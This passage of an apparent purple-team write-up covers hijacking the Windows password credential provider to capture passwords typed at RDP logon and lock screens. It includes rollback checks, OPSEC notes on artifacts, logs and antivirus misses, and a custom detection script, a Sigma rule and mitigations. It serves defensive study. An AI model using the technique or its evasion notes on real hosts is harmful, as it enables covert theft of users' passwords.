reg query "HKLM\SOFTWARE\Classes\CLSID\{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}\InprocServer32" /ve
(Get-Acl 'Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Classes\CLSID\{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}\InprocServer32').Owner
Test-Path C:\Windows\System32\cplog2.dll, C:\Windows\Temp\cp.log, C:\Windows\Temp\cp_real.txt, C:\Windows\Temp\cp_owner_backup.txt, C:\Windows\Temp\cp_acl_backup.txt, C:\Windows\Temp\cp_rollback_all.ps1
schtasks /query /tn HealthChk
```

![Figure 21](shots/L7_final_state.png)

*Figure 21 - The host after the rollback, checked by hand.*

Six files absent, the factory value, TrustedInstaller as the owner, no task.

## What was captured

Table 4 - Scenarios in which a typed password reached `cp.log`, by host.

| Scenario | host-a (Server 2019) | host-b (Windows 10) | host-c (Server 2016) |
|---|---|---|---|
| Logon typed at the RDP logon screen, NLA off | yes | yes | yes |
| Password typed at the lock screen after `cp-force` | yes | yes | yes |
| Password typed at the lock screen after a local lock by task | yes | yes | not run |
| Password typed at the console lock screen | not run | yes | yes |
| Reconnect to an existing session, nothing typed | no password: nothing was typed | the same | the same |
| Reconnect with the password typed at the logon tile | yes | not run | not run |

In every one of these the clear text came from `SetStringValue`. The serialization blob never carried the typed password, on any of the three hosts. One thing differs by host. On Server 2019 `LogonUI.exe` held the shim only while a logon or lock screen was open, and the rollbacks there returned 0 with the test session still signed in. On host-c and host-b an open lock screen outlived a rollback: once on the first, five times on the second. That is why the rollback returns 1 and names the holder instead of forcing the file.

## OPSEC

Table 5 lists what the trap leaves on the host. The shim, its three backups, the loot and the changed key live from `cp-trap` to the rollback. From Kali, everything else is gone within seconds of the command that made it.

Table 5 - Artifacts of the trap and what removes them

| Artifact | Where | When it exists | What removes it |
|---|---|---|---|
| The shim, `cplog2.dll` (349,728 bytes) | `C:\Windows\System32` | From `cp-trap` to the rollback | `cp-rollback` |
| Backups of the provider key: `cp_real.txt`, `cp_owner_backup.txt`, `cp_acl_backup.txt` | `C:\Windows\Temp` | From `cp-trap` to the rollback | `cp-rollback` |
| The loot, `cp.log` | `C:\Windows\Temp` | After the first typed password, until the rollback | `cp-rollback` deletes it, so read it first |
| The provider key: default value, owner, access list | `HKLM\SOFTWARE\Classes\CLSID\{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}\InprocServer32` | From `cp-trap` to the rollback | `cp-rollback`: value and type from `cp_real.txt` or the factory default, owner and access list from the backups |
| The uploads (`cplog2_signed.dll`, `cp_mode3c.ps1`, `cp_rollback_all.ps1`) and the reports (`cp3c_out.txt`, `cp_rb_out.txt`) | `C:\Windows\Temp` | Seconds, during one command | `trap_rdp` right after the command; by hand in a local run. The rollback script deletes itself |
| The tasks `HealthChk` and `SysLock` | Task Scheduler, `C:\Windows\System32\Tasks` | Seconds | `trap_rdp` right after the command. The rollback script deletes its own task |
| The shim loaded in `LogonUI.exe` | Memory of a logon or lock screen that is open | Until that screen is closed | Nothing. The rollback returns rc=1 and names the process |
| The signing certificate of the tool | `LocalMachine\Root`, `LocalMachine\TrustedPublisher` | Only if an earlier version left it | `cp-rollback`, when it finds it |
| Event records | Task Scheduler, PowerShell, RDP and WinRM logs | Until the log rotates | Nothing in the tool |

`cp-rollback` removes everything in the table except a shim that an open screen still holds and the event records. It prints a reminder about them after every run. TaskScheduler/Operational, PowerShell/Operational and the TerminalServices logs held the chain on our hosts without any setup. WinRM added a fourth.

TaskScheduler/Operational follows `HealthChk` from event 106 to 141. The task lives for seconds, so a registration and a deletion seconds apart is the pattern. Event 200 carries the image of the action only, `powershell.EXE`, without arguments. Event 106 names `S-1-5-18`: the account the task runs as, not the one that created it. The classic "Windows PowerShell" log has what 200 lacks. Event 400 holds the full command line of the task, and 800 the `Add-Type` that compiles the P/Invoke. The same log holds every command of the operator's WinRM session, the `Select-String` that reads `cp.log` included.

PowerShell/Operational 4104 holds the full text of both scripts, `cp_mode3c.ps1` and `cp_rollback_all.ps1`. The task puts it there, and so does the upload: `evil-winrm upload` carries a file as the text of a PowerShell command. In an hour of tests on host-c that left 179 events in that log. The content goes through AMSI. Another script of ours, one that dumps LSASS, got `HackTool:PowerShell/Lsassdump.A` on that host when it was sent the same way; our two did not (December 9, an earlier version of the scripts). On host-c that log was on without any policy we set; we never found out why.

WinRM/Operational 91 records one WSMan shell per command, with the account of the operator and the address of our Kali machine. One test on host-a left 26 of them in three minutes. The RDP connections of the user are in the TerminalServices logs too.

With four audit subcategories on and a SACL on the provider key, the Security log holds the chain end to end. It shows 4624 for each command of the operator, 4688 with command lines, 4698 and 4699 for the task, then 4657 and 4670 for the key. None of the three hosts audited logons by default. The `SourceNetworkAddress` field of 4624 was empty; the address of the Kali machine sits in WinRM 91 alone.

The tool never opens the memory of LSASS. The current version does not import its certificate or change NLA, and it touches no log.

We did not examine what the rollback leaves behind in Amcache, ShimCache, the USN journal, `$MFT`, the transaction logs of the SOFTWARE hive or Prefetch.

Antivirus, in three facts, each with the KSN state of its runs. On host-c, Microsoft Defender with cloud protection off reported `found no threats` three times for the shim and the two scripts, and 0 detections over the runs. On host-a and host-b, KES 12.12.0.522 with KSN off found nothing in the same three files and logged 0 events for the whole chain. KES did not react in October either, even to an unsigned shim, but the KSN state of those runs was never recorded. We have no run with KSN on or with the Defender cloud on, so this article claims nothing about the tool when either of them is enabled.

## What surprised us

`evil-winrm` reported a successful upload and wrote 0 bytes. `trap_rdp` now checks the size of each uploaded file and tries again, up to three times.

The first shim parsed only `GetSerialization`, and we expected the password inside the serialization blob. The domain and the user were there in clear text. The password field held a value that started with `@@D`: never the typed password, in 30 distinct blobs from all three operating systems. We still do not know what that value is or where Windows turns it back into the password. The clear text came after we added a second capture point, `SetStringValue`. On host-b it fires on every change of the password field: 32 `CAP|typed|` lines from one run.

A reconnect to an RDP session that already existed gave us no password. Nobody types one, so the shim has nothing to write. That is where `cp-force` comes from: it locks the active session of the user, so the password at the unlock goes through the shim. On host-a, a reconnect with the password typed at the screen was captured.

On host-b, the Russian Windows 10, `cp-trap` stopped with rc=1: `the provider key was not read`. The answer was there: `reg query` names the default value `(по умолчанию)` on that host, and it came back as CP866 mixed with CP1251. The fix recovers the CP866 bytes and matches `(по умолчанию)` regardless of case. That afternoon's pass ran on a prototype built for the Russian OS. The merged tool ran on host-b that evening and on both KES hosts on December 14.

On December 9 we ran `cp-trap` a second time on a live trap. The installer aborted with `CP3C|ABORT: already deployed`, as it should. But it had already rewritten the backups of the owner and the DACL, the files the rollback restores from. The installer now checks first and changes last. Two days later the second `cp-trap` ended in 1.4 s with rc=3, `TRAP ALREADY INSTALLED`, and the backups of the first install were untouched.

On host-c the console session locked itself at 21:08:02, and we ran `cp-rollback` at 21:14. It returned rc=1: `ROLLBACK INCOMPLETE: 2 files left - the shim is still loaded`. The key was restored, but that lock screen still held the old shim. At 21:25:51 the operator unlocked the console with the domain administrator account. The shim logged the password and created `cp.log` again, after the rollback had deleted it. The same rc=1 came back five times on host-b the next day, until we restarted its two `LogonUI` processes with a one-off SYSTEM task. The rule we took from it: read the loot before the rollback, and close every open screen first.

## Cleanup, verified

`cp-rollback` restores the provider key from the three backups: value and type from `cp_real.txt` (or the factory default), owner and access list from the other two. It then removes the shim, the backups, `cp.log` and the task `HealthChk`. Its exit code is the number of problems left: 0 on all three hosts, in 13 to 18 seconds, and a control logon afterwards worked and captured nothing. We checked from the host too: `reg query`, the owner of the key, `Test-Path` for five files, `schtasks /query`, `tasklist /m cplog2.dll`. Everything matched the state before the pass.

Figure 13 and Figure 14 above show the command and the host afterwards. The last line of that output, `ROLLBACK COMPLETE - NO TRACES LEFT`, is the tool's own wording and we left it as it prints. It holds for the files, the key and the tasks of the tool. The event logs of the OPSEC section remain.

## Detection and mitigation

One sign is unconditional: the module behind CLSID `{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}`, the built-in password provider. It has to be `credprovs.dll`, signed by Microsoft. Anything else is not the factory state. On our hosts the factory value was `%SystemRoot%\system32\credprovs.dll` (`REG_EXPAND_SZ`) on Windows 10 and Server 2016 and `C:\Windows\system32\credprovs.dll` (`REG_SZ`) on Server 2019.

The registered providers are listed under `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Authentication\Credential Providers` [20]. The example below checks each listed provider and returns one object for each provider whose registry key it can read.

```powershell
# Suspect = the module is not the Microsoft one in System32, or the built-in password provider is not credprovs.dll
$root = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Authentication\Credential Providers'
Get-ChildItem $root | ForEach-Object {
  $clsid = $_.PSChildName
  $key = Get-Item "HKLM:\SOFTWARE\Classes\CLSID\$clsid\InprocServer32" -ErrorAction SilentlyContinue
  if (-not $key) { return }
  $dll = [Environment]::ExpandEnvironmentVariables([string]$key.GetValue('', $null, 'DoNotExpandEnvironmentNames'))
  $sig = if ($dll -and (Test-Path -LiteralPath $dll)) { Get-AuthenticodeSignature -LiteralPath $dll } else { $null }
  $ms = [bool]($sig -and $sig.Status -eq 'Valid' -and $sig.SignerCertificate.Subject -like 'CN=Microsoft Windows*')
  [pscustomobject]@{
    CLSID   = $clsid
    Module  = $dll
    Suspect = (-not $ms) -or ($dll -notlike "$env:SystemRoot\System32\*") -or
              ($clsid -eq '{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}' -and $dll -notlike '*\credprovs.dll')
  }
}
```

We parsed this example with PowerShell 7.2 on Kali but did not run it on Windows. On host-a and host-b, a separate check of the clean systems returned `0 suspect of 18` and `0 suspect of 22`. With the trap installed, it showed one suspect: the built-in password provider pointing at `C:\Windows\System32\cplog2.dll`. `Suspect` means "not the Microsoft module in System32", nothing more. Microsoft divides providers into system and third-party [11]; a VPN or smart card provider of a third party would land in the suspect list too, so a host needs its own baseline.

Sysmon wrote event 13 for both writes of the value, at the install and at the rollback: `TargetObject=HKCR\CLSID\{60b78e88-…}\InProcServer32\(Default)`. We confirmed it on host-b, which runs Sysmon 15.21 with the SwiftOnSecurity template. That configuration keeps a rule for `InprocServer32\(Default)` and has image loading off [4]. The change of owner and DACL leaves no Sysmon event. event 7, `LogonUI.exe` loading `cplog2.dll` with `Signed=false`, came only after we switched image loading on for `LogonUI.exe`: 2 loads of the shim out of 332. Sysmon counts our self-signed certificate as not signed.

The public Sigma and Elastic rules we read on December 10 to 15, 2026 are written for a new provider. The Sigma rule that mentions the `Credential Providers` key is limited to `CurrentVersion`, so a write under `Classes\CLSID` stays outside it. The Sigma rule for built-in CLSIDs lists 15 of them, not this one, and wants the DLL in a user profile or in Temp. The Elastic rule on `InprocServer32` fires on paths under `\Users` and `\ProgramData`, or on the file `scrobj.dll`. [1] [2] The sysmon-modular configuration does have an entry for the `Credential Providers` key [3].

The rules miss the one write that matters, so we wrote our own. It watches the default value of `InprocServer32` for the built-in password provider and fires on anything but the three spellings of the factory value:

```yaml
title: Built-In Password Credential Provider Hijacked Via InprocServer32 Default Value
id: 1835be17-4bf5-4e5e-afce-fde87b289df6
status: experimental
description: |
    The default value of InprocServer32 of the built-in Password Credential Provider
    (CLSID {60b78e88-ead8-445c-9cfd-0b87f74ea6cd}) was set to a module other than the built-in
    credprovs.dll. LogonUI creates this provider from that single value, so a DLL put there
    is loaded into every new logon and lock screen and can read the passwords typed there while
    the password tile keeps working. The factory value is allow-listed, so restoring it does not fire.
references:
    - https://attack.mitre.org/techniques/T1556/
    - https://learn.microsoft.com/en-us/windows/win32/secauthn/credential-providers-in-windows
    - https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_persistence_com_hijacking_builtin.yml
    - https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_asep_reg_keys_modification_currentversion.yml
    - https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_asep_reg_keys_modification_classes.yml
date: 2026-12-16
tags:
    - attack.credential-access
    - attack.persistence
    - attack.defense-impairment
    - attack.t1556
    - attack.t1112
    - attack.t1546.015
logsource:
    product: windows
    category: registry_set
detection:
    selection:
        TargetObject|endswith: '\CLSID\{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}\InprocServer32\(Default)'
    filter_main_builtin:
        Details:
            - '%%SystemRoot%%\system32\credprovs.dll'    # REG_EXPAND_SZ as Sysmon logs it: percent signs are doubled
            - '%SystemRoot%\system32\credprovs.dll'      # the same value after a pipeline undoubles them
            - 'C:\Windows\system32\credprovs.dll'        # REG_SZ: the factory form on Windows Server 2019
    condition: selection and not 1 of filter_main_*
falsepositives:
    - Windows servicing that writes the factory value in another spelling; add that spelling to the filter
level: high
```

We ran it offline against the saved records of our purple-team passes. The `sigma` command turned it into an SQL query, and a small script ran that query over text transcriptions of the Sysmon log of host-b, not over `.evtx` files or in a SIEM. It fired on all 7 installs and on none of the 7 rollbacks, and it ignored the 53 other event 13 records of the same windows.

Upper-case keys, single percent signs and a deleted value, cases our hosts never produced, went into 12 invented records, and each came out as intended. A variant for Security event 4657, with `service: security`, fired on the 2 saved installs and on none of the 3 rollbacks. Both rules and a one-provider form of the integrity check are in the `detection` folder that comes with this article. That form passed 10 cases with a mocked registry and a mocked signature, in PowerShell 7.2 on Linux; it ran on no Windows host.

Where they are blind: without Sysmon there is no event 13, and host-a had none. Event 4657 needs the audit policy and the SACL described below. The rules see the write, not the state: a shim installed before the oldest record of the log leaves nothing to match, which is why the integrity check should run on a schedule. One CLSID is watched, and two other registered providers on our hosts load `credprovs.dll` too. The owner and the access list of the key are in neither event.

Security 4657 (the value) and 4670 (the owner, then the access list) need the audit on and a SACL placed directly on `InprocServer32`. An inheritable ACE on the parent key `CLSID\{…}` is not enough. It reached the existing subkey on Windows 10 and produced no event on Server 2019. In 4657 the subject is SYSTEM (`S-1-5-18`), and `SubjectUserName` is the machine account, so do not filter on the user name. We switched four audit subcategories on together and did not test which one each event needs on its own.

Three proposed indicators proved unreliable in our tests.

- 4673/4674. Under SYSTEM there were 0 events. The 111 and 2040 events of one run came from the session of the operator, from KES and from applications of the user, on unrelated objects.
- "The owner is not TrustedInstaller". On a clean host, 12 of the 18 factory providers on Server 2019 and 15 of the 22 on Windows 10 belong to SYSTEM.
- "The type is REG_SZ". That is the factory type on Server 2019.

For the defense:

- Turn NLA on for RDP. The client then passes the credentials itself, so there is usually no logon screen for the shim. We never ran a capture with NLA on.
- Limit the local administrators on RDS hosts (LAPS, PAW). The chain is built on the rights of an administrator plus a task as SYSTEM.
- Watch the owner and the access list of the provider keys against a baseline, and run the integrity check above on a schedule.
- Do not count on the "Exclude credential providers" policy. It lets an administrator list the CLSIDs of providers to exclude [20], and it does not look at the module. An in-place hijack keeps the built-in CLSID, so there is nothing to put on that list. We did not test the policy on our hosts.

Do not wait for a patch. Microsoft counts administrators as part of the trusted computing base. [9]

## Responsible use

Run this only on systems where you have written permission to capture passwords. `cp.log` holds the password of everybody who logged on to or unlocked the host while the trap was installed; report every one of them, because each needs a reset. Remove the trap with `cp-rollback` and nothing else: if you delete `cp_real.txt` or a `cplog*.dll` by hand while the shim is loaded, the logon screen of the host breaks.

## Conclusion

On Server 2016, Server 2019 and Windows 10, with NLA off, one registry value was enough to receive the passwords typed at RDP logon and lock screens, and LSASS was never touched. Every rollback that met no open lock screen returned the host to the state we had recorded before the run.

Not tested, in one place:

- NLA enabled.
- A new logon at the console, UAC prompts, a password change from the logon screen.
- Windows 11, 32-bit systems.
- KES with KSN on; Defender with cloud protection on.
- A PIN or a smart card logon while the built-in password provider is hijacked.
- WDAC and AppLocker.
- LSA protection and Credential Guard. By construction they should not matter, since the shim never goes near LSASS, but we did not test that.

The open question is the first line. With NLA on, does the RDP client hand the password to the provider through `SetSerialization`? If it does, the requirement of disabled NLA disappears; if it does not, the boundary is real. We have not run that pass.

## References and acknowledgements

1. SigmaHQ. CurrentVersion Autorun Keys Modification; Classes Autorun Keys Modification; `registry_set_persistence_com_hijacking_builtin.yml` (COM hijacking of built-in CLSIDs). GitHub. <https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_asep_reg_keys_modification_currentversion.yml>, <https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_asep_reg_keys_modification_classes.yml>, <https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_persistence_com_hijacking_builtin.yml>
2. Elastic detection rules, `persistence_suspicious_com_hijack_registry.toml`. GitHub. <https://github.com/elastic/detection-rules/blob/main/rules/windows/persistence_suspicious_com_hijack_registry.toml>
3. olafhartong. sysmon-modular, `12_13_14_registry_event/include_windows_credential_providers.xml`. GitHub. <https://github.com/olafhartong/sysmon-modular/blob/master/12_13_14_registry_event/include_windows_credential_providers.xml>
4. SwiftOnSecurity. sysmon-config. GitHub. <https://github.com/SwiftOnSecurity/sysmon-config/blob/master/sysmonconfig-export.xml>
5. Credentials Processes in Windows Authentication. Microsoft Learn. <https://learn.microsoft.com/en-us/windows-server/security/windows-authentication/credentials-processes-in-windows-authentication>
6. Tyler Wrightson. Capturing Windows 7 Credentials at Logon Using Custom Credential Provider. leetsys, 2012. <https://blog.leetsys.com/2012/01/02/capturing-windows-7-credentials-at-logon-using-custom-credential-provider>
7. SampleWrapExistingCredentialProvider, Windows SDK 7 samples. GitHub. <https://github.com/pauldotknopf/WindowsSDK7-Samples/tree/master/security/credentialproviders/samplewrapexistingcredentialprovider>
8. mimikatz, `mimilib/kcredentialprovider.c`. GitHub. <https://github.com/gentilkiwi/mimikatz/blob/master/mimilib/kcredentialprovider.c>
9. Microsoft Security Servicing Criteria. MSRC. <https://www.microsoft.com/en-us/msrc/windows-security-servicing-criteria>
10. MITRE ATT&CK. T1556: Modify Authentication Process. <https://attack.mitre.org/techniques/T1556/>
11. Credential Providers in Windows. Microsoft Learn. <https://learn.microsoft.com/en-us/windows/win32/secauthn/credential-providers-in-windows>
12. ICredentialProviderCredential::GetSerialization. Microsoft Learn. <https://learn.microsoft.com/en-us/windows/win32/api/credentialprovider/nf-credentialprovider-icredentialprovidercredential-getserialization>
13. KERB_INTERACTIVE_LOGON. Microsoft Learn. <https://learn.microsoft.com/en-us/windows/win32/api/ntsecapi/ns-ntsecapi-kerb_interactive_logon>
14. MSV1_0_INTERACTIVE_LOGON. Microsoft Learn. <https://learn.microsoft.com/en-us/windows/win32/api/ntsecapi/ns-ntsecapi-msv1_0_interactive_logon>
15. Configure Network Level Authentication for Terminal Services Connections. Microsoft Learn, archive of Windows Server 2008. <https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc732713(v=ws.10)>
16. ICredentialProviderCredential::SetStringValue. Microsoft Learn. <https://learn.microsoft.com/en-us/windows/win32/api/credentialprovider/nf-credentialprovider-icredentialprovidercredential-setstringvalue>
17. Stealing Plaintext Windows Credentials: LogonStealer. Medium, October 13, 2026. <https://medium.com/@s12deff/stealing-plaintext-windows-credentials-logonstealer-26bbed6c3875>
18. Malware Resurrector via Windows Credential Provider DLL Sideloading. Medium, September 20, 2026. <https://medium.com/@s12deff/malware-resurrector-via-windows-credential-provider-dll-sideloading-c82efeac4054>
19. Capturing Windows 2k and XP Credentials at Logon Using Stub GINA dll. leetsys, 2013. <https://blog.leetsys.com/2013/11/03/capturing-windows-2k-and-xp-credentials-at-logon-using-stub-gina-dll/>
20. ADMX_CredentialProviders Policy CSP (Exclude credential providers). Microsoft Learn. <https://learn.microsoft.com/en-us/windows/client-management/mdm/policy-csp-admx-credentialproviders>

We thank Tyler Wrightson for the 2012 write-up, the authors of mimikatz and LogonStealer for publishing their code and findings, and the authors of the Sysmon configurations we read.

Written by **system**
